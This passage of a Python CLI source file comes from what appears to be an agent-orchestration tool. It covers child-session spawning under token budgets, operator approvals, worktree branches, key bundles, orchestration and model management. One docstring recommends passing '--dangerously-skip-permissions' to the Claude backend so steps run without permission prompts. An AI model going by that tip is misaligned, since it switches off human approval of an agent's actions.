    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    root: Path | None = _TREE_ROOT_OPT,
) -> None:
    """Prove the edge, reserve the child's budget and register its envelope.

    The starter runs this and picks the child's session. Exit codes: 0
    started, 1 refused, 3 refused and sent to the operator as an ask, 2
    bad input.
    """
    from opendaisugi import tree

    env = _tree_envelope(envelope)
    res = _tree_run(
        lambda: tree.spawn(
            data_dir,
            _warden_root_of(root, data_dir),
            env,
            parent=parent,
            session=session,
            tokens=tokens,
            turns=turns,
            timeout_ms=timeout_ms,
        )
    )
    if res.status == "started":
        typer.echo(f"started {session} under {parent} → {res.path}")
        if res.inherited is not None:
            typer.echo(f"{session} takes the deadline of {parent}: {json.dumps(res.inherited)}.")
        return
    typer.echo(
        f"not started: the edge from {parent} to {session} is refused: {'; '.join(res.reasons)}",
        err=True,
    )
    if res.status == "asked":
        typer.echo(
            f"{parent} has had {tree.ASK_AFTER} proposals refused, so this one goes to the "
            f"operator as ask {res.ask_id}.",
            err=True,
        )
        typer.echo(
            f"The operator answers it with: daisugi tree answer {res.ask_id} allow|deny", err=True
        )
        raise typer.Exit(code=3)
    raise typer.Exit(code=1)


@tree_app.command("run")
def tree_run_cmd(
    stdin_mark: str = typer.Argument("-", metavar="-", help="Read the request on stdin."),
    parent: str = typer.Option(..., "--parent", help="The parent's session id."),
    session: str | None = typer.Option(
        None, "--session", help="The child's session id (default: one minted from the parent)."
    ),
    profile: str = typer.Option(..., "--profile", help="The agent profile the child runs on."),
    model: str | None = typer.Option(None, "--model", help="The model id (free text)."),
    tokens: int | None = typer.Option(None, "--tokens", help="Tokens to reserve for the child."),
    turns: int | None = typer.Option(None, "--turns", help="Turns to reserve for the child."),
    parent_tokens_used: int | None = typer.Option(
        None, "--parent-tokens-used", help="The tokens the parent used itself so far."
    ),
    parent_turns_used: int | None = typer.Option(
        None, "--parent-turns-used", help="The turns the parent used itself so far."
    ),
    keys_fd: int | None = typer.Option(
        None, "--keys-fd", help="Read the resolved agent profiles, with keys, from this descriptor."
    ),
    timeout_ms: int = _Z3_EDGE_OPT,
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    root: Path | None = _TREE_ROOT_OPT,
    sprig_fence: bool = typer.Option(
        False,
        "--sprig-fence",
        help="Start nothing unless DAISUGI_SPRIG_FENCE names the fence sprig runs under.",
    ),
    parallel: int | None = typer.Option(
        None, "--parallel", help="Branches live at once when the request has attempts (default 4)."
    ),
    check: list[str] = typer.Option(
        [], "--check", help="NAME=COMMAND: a hard check run in each branch's worktree."
    ),
    judge: str | None = typer.Option(
        None, "--judge", help="PROFILE/MODEL that judges the branches (another family)."
    ),
    narrow: str | None = typer.Option(
        None,
        "--narrow",
        metavar="PATH",
        help="A second envelope every call of the child must also pass (the parent's persona envelope).",
    ),
) -> None:
    """Start a child of the tree on sprig, wait for it, and end it: the one starter.

    stdin is {task, envelope, tools, max_turns}. It proves the edge and
    reserves the budget (as spawn), starts sprig with the reservation as
    --max-turns and --max-tokens, and ends the child with its branch
    total. Prints {status, session, answer, tokens_used, turns_used,
    reasons, ask_id}. Exit codes: 0 ran, 1 refused or failed, 3 sent to
    the operator as an ask (nothing starts), 2 bad input.

    With attempts (2 to 8) and why in the request it starts that many
    children in parallel, each in its own git worktree, ranks the ones that
    pass their checks, and goes on with the leader (a card opens). The reply
    adds branches, leader, choice_id and ranking.
    """
    from pydantic import ValidationError

    from opendaisugi import agent_profiles, tree_branch, tree_run
    from opendaisugi.models import Envelope

    what = "Tried to read the tree run request on stdin."
    fix = "Fix the request and run again."
    if stdin_mark != "-":
        _fail(what, "The only argument is -, for stdin.", fix, code=2)
    try:
        req = tree_run.read_request(sys.stdin.buffer.read())
    except ValueError as e:
        _fail(what, str(e), fix, code=2)
    try:
        envelope = Envelope.model_validate(req["envelope"])
    except ValidationError as exc:
        _fail(what, f"envelope is not a valid envelope: {_envelope_why(exc)}", fix, code=2)
    bundle = b""
    if keys_fd is not None:
        try:
            with os.fdopen(keys_fd, "rb") as fh:
                bundle = fh.read()
        except OSError:
            _fail(
                "Tried to read the agent profiles.",
                f"Descriptor {keys_fd} cannot be read.",
                "Pass the descriptor the profiles are on.",
                code=2,
            )
    profiles = agent_profiles.from_bundle(bundle)
    warden_root = _warden_root_of(root, data_dir)
    # DAISUGI_SPRIG_FENCE: the fence prefix sprig starts under (FN-R-25).
    # A value that is not a list of words refuses, and so does a run that
    # coppice marks --sprig-fence with no fence named: never run unfenced
    # by accident (FN-R-28).
    fence: list[str] | None = None
    raw_fence = os.environ.get("DAISUGI_SPRIG_FENCE", "")
    if raw_fence:
        try:
            words = json.loads(raw_fence)
        except ValueError:
            words = None
        if (
            not isinstance(words, list)
            or len(words) < 2
            or not all(isinstance(w, str) for w in words)
        ):
            _fail(
                "Tried to start sprig under the fence.",
                "DAISUGI_SPRIG_FENCE is not a JSON list of the fence's words.",
                "Set it to the fence command, as coppice does, or unset it.",
                code=2,
            )
        fence = words
    elif sprig_fence:
        _fail(
            "Tried to start sprig under the fence.",
            "--sprig-fence is set, but DAISUGI_SPRIG_FENCE is not.",
            "Set DAISUGI_SPRIG_FENCE to the fence command, as coppice does.",
            code=2,
        )
    attempts = req.get("attempts")
    if attempts is not None and attempts != 1:
        if session is not None:
            _fail(what, "--session cannot name a child when the request has attempts.", fix, code=2)
        checks = []
        for raw in check:
            name, sep, cmd = raw.partition("=")
            try:
                argv = shlex.split(cmd)
            except ValueError:
                argv = []
            if not sep or not name or not argv:
                _fail(what, f"--check wants NAME=COMMAND, not {raw!r}.", fix, code=2)
            checks.append({"name": name, "argv": argv, "required": True})
        run = _tree_run(
            lambda: tree_branch.run_branches(
                data_dir,
                warden_root,
                parent=parent,
                envelope=envelope,
                profiles=profiles,
                profile_name=profile,
                model=model,
                tokens=tokens,
                turns=turns,
                parent_tokens_used=parent_tokens_used,
                parent_turns_used=parent_turns_used,
                task=req["task"],
                tools=list(req["tools"]),
                max_turns=req.get("max_turns"),
                cwd=os.getcwd(),
                timeout_s=int(envelope.permissions.max_execution_time_s),
                sprig_binary=os.environ.get("DAISUGI_SPRIG", "sprig"),
                environ=dict(os.environ),
                attempts=attempts,
                why=req["why"],
                parallel=parallel,
                checks=checks,
                judge=judge,
                fence=fence,
                timeout_ms=timeout_ms,
                narrow=narrow,
            )
        )
        typer.echo(json.dumps(run.doc()))
        raise typer.Exit(code=2 if run.usage else {"ran": 0, "asked": 3}.get(run.status, 1))
    node = _tree_run(
        lambda: tree_run.run_node(
            data_dir,
            warden_root,
            parent=parent,
            session=session,
            envelope=envelope,
            profiles=profiles,
            profile_name=profile,
            model=model,
            tokens=tokens,
            turns=turns,
            parent_tokens_used=parent_tokens_used,
            parent_turns_used=parent_turns_used,
            task=req["task"],
            tools=list(req["tools"]),
            max_turns=req.get("max_turns"),
            cwd=os.getcwd(),
            timeout_s=int(envelope.permissions.max_execution_time_s),
            sprig_binary=os.environ.get("DAISUGI_SPRIG", "sprig"),
            environ=dict(os.environ),
            timeout_ms=timeout_ms,
            fence=fence,
            narrow=narrow,
        )
    )
    typer.echo(json.dumps(node.doc()))
    raise typer.Exit(code={"started": 0, "asked": 3}.get(node.status, 1))


@tree_app.command("prune-branches")
def tree_prune_branches_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Remove the worktrees of branches whose card is closed or never opened.

    A running branch and a branch of an open card stay.
    """
    from opendaisugi import tree_branch

    removed = tree_branch.prune_branches(data_dir)
    if json_output:
        typer.echo(json.dumps({"removed": removed}))
    elif removed:
        typer.echo("Removed the worktrees of " + ", ".join(removed) + ".")
    else:
        typer.echo("No worktree to remove.")


@tree_app.command("adopt")
def tree_adopt_cmd(
    session: str = typer.Argument(..., help="The branch session whose edits to take."),
    cwd: str | None = typer.Option(
        None, "--cwd", help="The tree to apply to. Default: the repository the branch came from."
    ),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Apply a branch's edits to your working tree.

    Nothing is copied unless you run this. It refuses, and changes nothing,
    when a file the edits touch has uncommitted changes or the edits do not
    apply cleanly.
    """
    from opendaisugi import tree_branch

    res = tree_branch.adopt(data_dir, session, cwd=cwd)
    if json_output:
        typer.echo(json.dumps(res.doc()))
    else:
        typer.echo(res.why)
    raise typer.Exit(code=2 if res.status == "refused" else 0)


@agent_profiles_app.command("list")
def agent_profiles_list_cmd(
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """List the agent profiles: name, wire, base URL, model, whether the key is set, the summary settings and the pando store."""
    from opendaisugi import agent_profiles

    profiles = agent_profiles.resolve(agent_profiles.configured_table(), os.environ)
    rows = agent_profiles.list_rows(profiles)
    for name in sorted(profiles.invalid):
        typer.echo(f"agent profile '{name}' is left out: {profiles.invalid[name]}", err=True)
    if json_output:
        typer.echo(json.dumps(rows, sort_keys=True, separators=(",", ":")))
        return
    for r in rows:
        typer.echo(
            f"{r['name']}\t{r['wire']}\t{r['base_url'] or '-'}\t{r['model'] or '-'}\t"
            + ("key set" if r["key_set"] else "key not set")
            + f"\tmax_tokens {r['max_tokens'] or '-'}\tthinking {r['thinking'] or '-'}"
            + f"\ttimeout_s {r['timeout_s'] or '-'}\tpando_store {r['pando_store'] or '-'}"
        )


@agent_profiles_app.command("bundle")
def agent_profiles_bundle_cmd(
    fd: int = typer.Option(..., "--fd", help="The descriptor to write the bundle to."),
) -> None:
    # Each key_env is read once. Only an operator-side root starter runs this.
    """Write the resolved agent profiles to a descriptor."""
    from opendaisugi import agent_profiles

    if 0 <= fd < 3:
        # Standard input, output or error would carry every key to a log.
        _fail(
            "Tried to write the agent profiles.",
            f"Descriptor {fd} is standard input, output or error.",
            "Pass a descriptor of 3 or more.",
            code=2,
        )
    profiles = agent_profiles.resolve(agent_profiles.configured_table(), os.environ)
    data, notes = agent_profiles.operator_bundle(profiles)
    for line in notes:
        typer.echo(line, err=True)
    try:
        with os.fdopen(fd, "wb") as fh:
            fh.write(data)
    except (OSError, ValueError):
        _fail(
            "Tried to write the agent profiles.",
            f"Descriptor {fd} cannot be written.",
            "Pass the descriptor the profiles go to.",
            code=2,
        )


@tree_app.command("end")
def tree_end_cmd(
    session: str = typer.Argument(..., help="The session that ended."),
    tokens_used: int | None = typer.Option(None, "--tokens-used", help="Tokens it used."),
    turns_used: int | None = typer.Option(None, "--turns-used", help="Turns it used."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    root: Path | None = _TREE_ROOT_OPT,
) -> None:
    """Record that a node ended; its parent gets the unspent budget back and its envelope is unregistered."""
    from opendaisugi import tree

    node, t = _tree_run(
        lambda: tree.end(
            data_dir,
            _warden_root_of(root, data_dir),
            session,
            tokens_used=tokens_used,
            turns_used=turns_used,
        )
    )
    typer.echo(f"ended {session}; its envelope is unregistered.")
    if node.parent is not None:
        for axis in ("tokens", "turns"):
            reserved, used = getattr(node, axis), getattr(node, axis + "_used")
            if reserved is not None and used is not None:
                back = max(0, reserved - used)
                typer.echo(f"{axis}: used {used} of {reserved}; {back} go back to {node.parent}.")


@tree_app.command("answer")
def tree_answer_cmd(
    ask_id: str = typer.Argument(..., help="The ask's id."),
    verdict: str = typer.Argument(..., help="allow or deny."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    root: Path | None = _TREE_ROOT_OPT,
) -> None:
    """Answer an ask: allow starts the child as proposed, marked not proved. Only the operator runs this."""
    from opendaisugi import tree

    ask, path = _tree_run(
        lambda: tree.answer(data_dir, _warden_root_of(root, data_dir), ask_id, verdict)
    )
    if path is None:
        typer.echo(f"denied {ask_id}; {ask['parent']} may propose again.")
    else:
        typer.echo(
            f"allowed {ask_id}: started {ask['session']} under {ask['parent']}, not proved → {path}"
        )


@tree_app.command("status")
def tree_status_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show the tree: each node's state, budgets and deadline, and the open asks. Reads only."""
    from opendaisugi import tree

    doc = tree.status_doc(data_dir)
    if json_output:
        typer.echo(json.dumps(doc, indent=2))
    else:
        typer.echo(tree.status_text(doc), nl=False)


@app.command("viz", hidden=True)
def viz_cmd(
    pathway_id: str = typer.Argument(
        None, help="Pathway id to visualize. Omit to list distilled pathways."
    ),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory (pathway store)."
    ),
    output: Path = typer.Option(
        None, "-o", "--output", help="Write the HTML here (default: <pathway_id>.html)."
    ),
) -> None:
    """Render a distilled pathway's plan as a standalone execution-monitor page.

    Produces a self-contained HTML file (all CSS/JS inline, no external fetches):
    the plan's dependency waves, per-step model sizing, and any step the
    envelope refuses — with its proven reason. Pure view; no LLM call, no writes
    beyond the output file.
    """
    from opendaisugi.pathway_store import PathwayStore
    from opendaisugi.viz import render_dag_html

    db = data_dir / "pathways.db"
    if not db.exists():
        typer.echo(
            f"No pathway store at {db}. Run `daisugi onboard` or `daisugi tend` first.",
            err=True,
        )
        raise typer.Exit(code=1)
    store = PathwayStore(db)

    if not pathway_id:
        rows = store.list_all()
        if not rows:
            typer.echo("No pathways distilled yet. Run `daisugi onboard` or `daisugi tend`.")
            return
        typer.echo(f"{len(rows)} pathway(s) — pass an id to `daisugi viz`:")
        for p in rows:
            typer.echo(f"  {p.id}  {p.task_description[:64]}")
        return

    pathway = store.get(pathway_id)
    if pathway is None:
        typer.echo(f"No pathway {pathway_id!r} in {db}. Run `daisugi viz` to list.", err=True)
        raise typer.Exit(code=1)

    # Title the page with the distilled task description (the pathway's envelope
    # may carry a terse per-trace task label from its source runs).
    envelope = pathway.envelope.model_copy(update={"task": pathway.task_description})
    html = render_dag_html(pathway.plan_template, envelope)
    out = output or Path(f"{pathway_id}.html")
    out.write_text(html, encoding="utf-8")
    typer.echo(f"Wrote {out} ({len(html)} bytes) — open it in a browser.")


@app.command("orchestrate", rich_help_panel="Run")
def orchestrate_cmd(
    prompt: str = typer.Argument(..., help="The prompt to run end to end."),
    envelope_path: "Path | None" = typer.Option(
        None,
        "--envelope",
        "-e",
        help="Envelope YAML (authorization boundary). If omitted, one is generated for the prompt.",
    ),
    budget: "int | None" = typer.Option(
        None,
        "--budget",
        "-b",
        help="Approximate token budget for the run (checks routing during execution). Omit for unbudgeted.",
    ),
    strict_budget: bool = typer.Option(
        False,
        "--strict-budget",
        help="Stop when the budget is exhausted instead of downgrading to a cheaper "
        "model. Note: --budget bounds mid-plan STEP ROUTING only — decompose and "
        "synthesis are overhead, outside it, so it is not a total-spend cap; and "
        "because a step's spend is counted before the check, this stops the NEXT "
        "step after the budget is crossed. No effect without --budget.",
    ),
    deterministic_synthesis: bool = typer.Option(
        False,
        "--deterministic-synthesis",
        help="Assemble the final answer from step outputs deterministically instead of "
        "with an LLM. On a reused distilled pathway (decompose skipped, shell/file/"
        "network steps run without inference) this is a fully inference-free run.",
    ),
    max_parallel: int = typer.Option(
        1,
        "--max-parallel",
        help="Run independent steps in the same dependency level concurrently, up to "
        "this many at once (1 = sequential, the default). Deterministic steps "
        "(shell/file/network) always qualify; LLM task steps qualify only when the "
        "run is unbudgeted (omit --budget), where model choice is order-independent.",
    ),
    model: str = typer.Option(
        "anthropic/claude-sonnet-4-20250514",
        "--model",
        help="Model used to decompose the prompt (and generate the envelope if none is given).",
    ),
    llm: str | None = typer.Option(
        None,
        "--llm",
        help="LLM backend: api | claude-code. Default: auto-detect.",
    ),
    stakes: str = typer.Option(
        "medium", "--stakes", help="Stakes for a generated envelope: low|medium|high."
    ),
    cost: bool = typer.Option(
        False,
        "--cost",
        help="Show a cost figure for the run — exact on the claude-code backend "
        "(Claude Code's own accounting), estimated on the API backend. Off by default.",
    ),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data dir (pathway store + journal)."
    ),
    json_output: bool = typer.Option(
        False, "--json", help="Emit the orchestration result as JSON."
    ),
    agent: str = typer.Option("claude", "--agent", help=_AGENT_HELP),
    tokens: int | None = typer.Option(None, "--tokens", help=_TOKENS_HELP),
    turns: int | None = typer.Option(None, "--turns", help=_TURNS_HELP),
) -> None:
    """Run PROMPT end to end: decompose → size → supervised execute → synthesize.

    The decomposed plan is verified against the envelope before it runs and each
    step is re-verified at execution time; each step routes to the cheapest capable
    model within the token budget. Repeat prompts may reuse a distilled pathway.

    With ``--llm claude-code``, forward extra flags to every ``claude -p`` call via
    the ``DAISUGI_CLAUDE_ARGS`` env var — e.g.
    ``DAISUGI_CLAUDE_ARGS='--dangerously-skip-permissions'`` so the backend can act
    without an interactive permission prompt (which otherwise makes steps fail).
    """
    from opendaisugi import Daisugi, console
    from opendaisugi.exceptions import DecompositionError, NoStepsError, OpenDaisugiError

    if stakes not in _VALID_STAKES:
        typer.echo(f"Invalid --stakes {stakes!r}; choose from {sorted(_VALID_STAKES)}.", err=True)
        raise typer.Exit(code=2)
    _check_agent(agent)
    _check_budget(tokens, turns)
    _check_llm_flag(llm)
    if llm is not None:
        os.environ["OPENDAISUGI_LLM_BACKEND"] = llm
    _echo_resolved(data_dir)

    envelope = None
    if envelope_path is not None:
        try:
            envelope = Envelope(**yaml.safe_load(envelope_path.read_text()))
        except FileNotFoundError:
            _fail(
                f"Tried to read the envelope {envelope_path}.",
                "The file does not exist.",
                "Check the path.",
                code=2,
            )
        except (yaml.YAMLError, ValueError) as e:
            _fail(
                f"Tried to read the envelope {envelope_path}.",
                f"It did not parse: {str(e).splitlines()[0]}",
                "Fix the file and run again.",
                code=2,
            )

    d = Daisugi(model=model, data_dir=data_dir)
    try:
        with console.step("orchestrating"):
            result = asyncio.run(
                d.orchestrate(
                    prompt,
                    envelope=envelope,
                    budget_tokens=budget,
                    stakes=stakes,
                    strict_budget=strict_budget,
                    synth_llm=not deterministic_synthesis,
                    max_parallel=max_parallel,
                    agent=agent,
                    agent_tokens=tokens,
                    agent_turns=turns,
                )
            )
    except NoStepsError:
        if json_output:
            typer.echo(json.dumps({"status": "no-steps", "prompt": prompt}))
        else:
            typer.echo("This prompt has no steps to run.")
            typer.echo(
                "daisugi orchestrate runs multi-step tasks under a verified envelope. "
                "For a plain question, ask your agent directly."
            )
        raise typer.Exit(code=0)
    except DecompositionError as e:  # DAG/policy/LLM-call failure, not zero-steps
        _fail(
            "Tried to decompose the prompt into a plan.",
            str(e),
            "Rephrase the prompt, or check the backend with `daisugi config`.",
        )
    except EnvelopeGenerationError as e:
        _fail("Tried to generate the envelope.", str(e), "Check the backend with `daisugi config`.")
    except OpenDaisugiError:  # already a three-part message; let main() render it
        raise
    except Exception as e:  # noqa: BLE001 — anything else is our bug
        _fail(
            "Tried to orchestrate the prompt.",
            f"{type(e).__name__}: {e}",
            "Run again with DAISUGI_DEBUG=1 and file the traceback as a bug.",
        )

    if json_output:
        payload = {
            "prompt": result.prompt,
            "status": result.status,
            "final_answer": result.final_answer,
            "reused_pathway": result.reused_pathway,
            "used_llm_synthesis": result.used_llm_synthesis,
            "budget": asdict(result.budget),
            "sizings": [asdict(s) for s in result.sizings],
            "steps": [
                {"step_id": s.step_id, "status": s.status, "rc": s.rc, "error": s.error}
                for s in result.session.steps
            ],
            "plan": result.plan.model_dump(mode="json"),
        }
        typer.echo(json.dumps(payload, indent=2, default=str))
    else:
        typer.echo(result.final_answer)
        typer.echo("")
        typer.echo(
            f"— orchestration ({result.status}"
            + (", reused pathway" if result.reused_pathway else "")
            + ") —"
        )
        # When the run didn't succeed, say WHY — otherwise the reader sees a final
        # answer plus a bare "failed" with no explanation (common cause: the
        # claude -p backend couldn't get tool permission; see DAISUGI_CLAUDE_ARGS).
        if result.status != "succeeded":
            for s in result.session.steps:
                if s.status in ("failed", "aborted", "rejected_halted") and s.error:
                    typer.echo(f"  {s.step_id}: {s.status} — {s.error}", err=True)
        for s in result.sizings:
            typer.echo(
                f"  {s.step_id}: difficulty={s.difficulty:.2f} → {s.tier} ({s.model})"
                + ("  [downgraded]" if s.downgraded else "")
            )
        b = result.budget
        spent = f"{b.spent}" + (f"/{b.total}" if b.total is not None else "")
        typer.echo(f"  budget: {spent} tokens across {b.step_count} model call(s)")
        if cost:
            if b.measured_cost_usd is not None:
                typer.echo(f"  cost:   ${b.measured_cost_usd:.4f} (exact — Claude Code accounting)")
            else:
                typer.echo(f"  cost:   ~${b.approx_cost_usd:.4f} (estimated)")

    if result.status != "succeeded":
        raise typer.Exit(code=1)


models_app = typer.Typer(
    name="models",
    help="The models the garden can use: a curated list, a search, and your choice.",
    no_args_is_help=True,
)
app.add_typer(models_app, name="models", hidden=True, rich_help_panel="Garden")


pack_app = typer.Typer(
    name="pack",
    help="The ML packs: a pinned Python with locked packages, for the jobs that stay in Python.",
    no_args_is_help=True,
)
app.add_typer(pack_app, name="pack", hidden=True)


def _pm():
    """opendaisugi.pack.manage, imported when a pack command runs."""
    from opendaisugi.pack import manage

    return manage


def _pack_ctx(data_dir: Path):
    """The pack context: the catalog OPENDAISUGI_PACK_CATALOG names (read
    here, at the edge, only), else the built-in one; the system packs in
    OPENDAISUGI_SYSTEM_PACKS, else /usr/lib/opendaisugi/packs."""
    from opendaisugi.pack import catalog, manage

    where = os.environ.get(catalog.CATALOG_ENV)
    return manage.Ctx(
        data_dir=Path(data_dir),
        cat=catalog.load(Path(where) if where else None),
        out=typer.echo,
        err=lambda line: typer.echo(line, err=True),
        env=None,
        system_dir=Path(os.environ.get(manage.SYSTEM_ENV) or manage.SYSTEM_PACKS),
    )


@pack_app.command("list")
def pack_list_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """List the packs and which are installed."""
    raise typer.Exit(code=_pm().list_packs(_pack_ctx(data_dir)))


@pack_app.command("status")
def pack_status_cmd(
    name: str | None = typer.Argument(None, metavar="[NAME]", help="One pack; default all."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Check the installed packs against their pins."""
    raise typer.Exit(code=_pm().status(_pack_ctx(data_dir), name))


@pack_app.command("install")
def pack_install_cmd(
    name: str = typer.Argument(..., metavar="NAME", help="The pack, such as train."),
    offline: str | None = typer.Option(
        None, "--offline", metavar="DIR", help="Install from a bundle (a directory or a .tar)."
    ),
    force: bool = typer.Option(False, "--force", help="Install again over an installed pack."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Install a pack: the pinned Python, a virtual environment, the locked wheels."""
    raise typer.Exit(code=_pm().install(_pack_ctx(data_dir), name, offline, force))


@pack_app.command("remove")
def pack_remove_cmd(
    name: str = typer.Argument(..., metavar="NAME"),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Delete a pack's directory, and nothing else."""
    raise typer.Exit(code=_pm().remove(_pack_ctx(data_dir), name))


@pack_app.command("bundle")
def pack_bundle_cmd(
    name: str = typer.Argument(..., metavar="NAME"),
    out: str = typer.Argument(..., metavar="OUT", help="A new directory, or a file ending .tar."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Fetch a pack's Python and wheels into OUT, for pack install --offline."""
    raise typer.Exit(code=_pm().bundle(_pack_ctx(data_dir), name, out))


@pack_app.command("run", context_settings={**_PASS_THROUGH, "allow_interspersed_args": False})
def pack_run_cmd(
    ctx: typer.Context,
    name: str = typer.Argument(..., metavar="NAME"),
    job: str = typer.Argument(..., metavar="JOB", help="selftest, train or vla-chunk."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Run one job in a pack's worker. Options go before NAME; every word
    after JOB goes to the job."""
    raise typer.Exit(code=_pm().run(_pack_ctx(data_dir), name, job, list(ctx.args)))


@models_app.command("list")
def models_list_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """List the curated models, the default for this box, and the one in use."""
    from opendaisugi import model_catalog as mc
    from opendaisugi.hardware import detect_voice_hardware

    cat = mc.load()
    hw = detect_voice_hardware()
    default = mc.default_model(hw, cat)
    chosen = mc.in_use(data_dir)
    if json_output:
        payload = {
            "hardware": {
                "ram_gb": hw.ram_gb,
                "vram_gb": hw.vram_gb,
                "class": mc.hardware_class(hw, cat),
            },
            "default": default,
            "in_use": chosen,
            "models": cat["models"],
        }
        typer.echo(json.dumps(payload, indent=2))
        return
    typer.echo(mc.hardware_line(hw, cat))
    if chosen:
        typer.echo(f"In use: {chosen} (recorded by daisugi models use).")
    else:
        typer.echo("In use: the default.")
    typer.echo("")
    for line in mc.table_lines(cat["models"]):
        typer.echo(line)
    typer.echo("")
    typer.echo(
        "Any other model works too: daisugi models search QUERY, then daisugi models use ID."
    )


@models_app.command("search")
def models_search_cmd(
    query: str = typer.Argument(..., metavar="QUERY", help="Text to search model ids for."),
    max_params: float = typer.Option(
        None,
        "--max-params",
        help="Largest size to show, in billions of parameters; 0 shows any size. "
        "Default: 8 on a capable box, 2 on a small one.",
    ),
    licenses: list[str] = typer.Option(
        None, "--license", help="Show only this license (repeatable), such as apache-2.0."
    ),
    limit: int = typer.Option(20, "--limit", min=1, max=100, help="Most results to show."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Search the Hugging Face API for models, filtered by size and license."""
    from opendaisugi import model_catalog as mc
    from opendaisugi.hardware import detect_voice_hardware

    cat = mc.load()
    if max_params is None:
        max_params = float(
            cat["search_max_params_b"][mc.hardware_class(detect_voice_hardware(), cat)]
        )
    lics = list(licenses or [])
    where = mc.endpoint(os.environ)
    try:
        rows = mc.search(query)
    except mc.Offline:
        if mc.offline_env(os.environ):
            typer.echo(
                "Offline: HF_HUB_OFFLINE is set, so the Hugging Face API was not asked.", err=True
            )
        else:
            typer.echo(f"Offline: the Hugging Face API at {where} could not be reached.", err=True)
        raise typer.Exit(code=1)
    except mc.HTTPStatus as exc:
        typer.echo(f"The Hugging Face API at {where} answered HTTP {exc.code}.", err=True)
        raise typer.Exit(code=1)
    except mc.BadAnswer:
        typer.echo(f"The Hugging Face API at {where} did not answer with a model list.", err=True)
        raise typer.Exit(code=1)
    shown = mc.filter_rows(rows, max_params, lics, limit)
    if json_output:
        payload = {
            "query": query,
            "endpoint": where,
            "max_params_b": max_params,
            "licenses": lics,
            "results": shown,
        }
        typer.echo(json.dumps(payload, indent=2))
        return
    size = "any size" if max_params <= 0 else f"up to {max_params:g}B parameters"
    lic = "any license" if not lics else "license " + " or ".join(lics)
    typer.echo(f'Search: "{query}" on {where}, {size}, {lic}.')
    typer.echo("")
    if not shown:
        typer.echo("No model matches.")
        return
    for line in mc.table_lines(shown):
        typer.echo(line)
    typer.echo("")
    typer.echo("Record one for the garden: daisugi models use ID")


@models_app.command("use")
def models_use_cmd(
    model_id: str = typer.Argument(
        ..., metavar="ID", help="A Hugging Face id, a local path or a GGUF file."
    ),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Record the model the garden uses. Any id, path or GGUF file is accepted."""
    from opendaisugi import model_catalog as mc

    if not model_id.strip():
        _fail(
            "A model id cannot be blank.",
            "models use records the id it is given, as given.",
            "run: daisugi models list",
            code=2,
        )
    path = mc.record_choice(data_dir, model_id)
    typer.echo(f"The garden now uses {model_id} (recorded in {path}).")


@models_app.command("pin")
def models_pin_cmd(
    repo: str = typer.Argument(
        ..., help="A Hugging Face repo id, such as ibm-granite/granite-4.1-3b-GGUF."
    ),
    suffix: str = typer.Option(
        ".gguf", "--suffix", help="File suffix to resolve (.gguf or .llamafile)."
    ),
    pull: bool = typer.Option(
        False, "--pull", help="Download the resolved file (pinned to its commit)."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Resolve a repo to a file pinned to its commit; --pull downloads it.

    The file name comes from the repo's own listing, never a guess.
    """
    from opendaisugi import model_registry as mr

    try:
        ref = mr.resolve_pinned(repo, suffix=suffix)
    except mr.NoMatchingFile as exc:
        typer.echo(str(exc), err=True)
        raise typer.Exit(code=2)

    path = None
    if pull:
        path = mr.download_pinned(ref, allow_download=True)

    if json_output:
        typer.echo(
            json.dumps(
                {
                    "repo_id": ref.repo_id,
                    "filename": ref.filename,
                    "revision": ref.revision,
                    "downloaded_path": path,
                },
                indent=2,
            )
        )
        return
    typer.echo(f"repo:     {ref.repo_id}")
    typer.echo(f"file:     {ref.filename}")
    typer.echo(f"revision: {ref.revision}   (immutable commit — reproducible)")
    if path:
        typer.echo(f"pulled:   {path}")
    else:
        typer.echo(f"\nDownload it (pinned):  daisugi models pin {repo} --suffix {suffix} --pull")


@app.command("start", rich_help_panel="Start here")
def start_cmd(
    enforce: bool = typer.Option(
        False, "--enforce", help="Install the warden in enforce mode (default: audit)."
    ),
    ask: bool = typer.Option(
        False,
        "--ask",
        help="Let the warden hand a would-deny to a present operator instead of denying "
        "outright. Needs --enforce — audit mode never denies, so there is nothing to ask.",
    ),
    no_ui: bool = typer.Option(False, "--no-ui", help="Do the setup, do not open the view."),
    dry_run: bool = typer.Option(
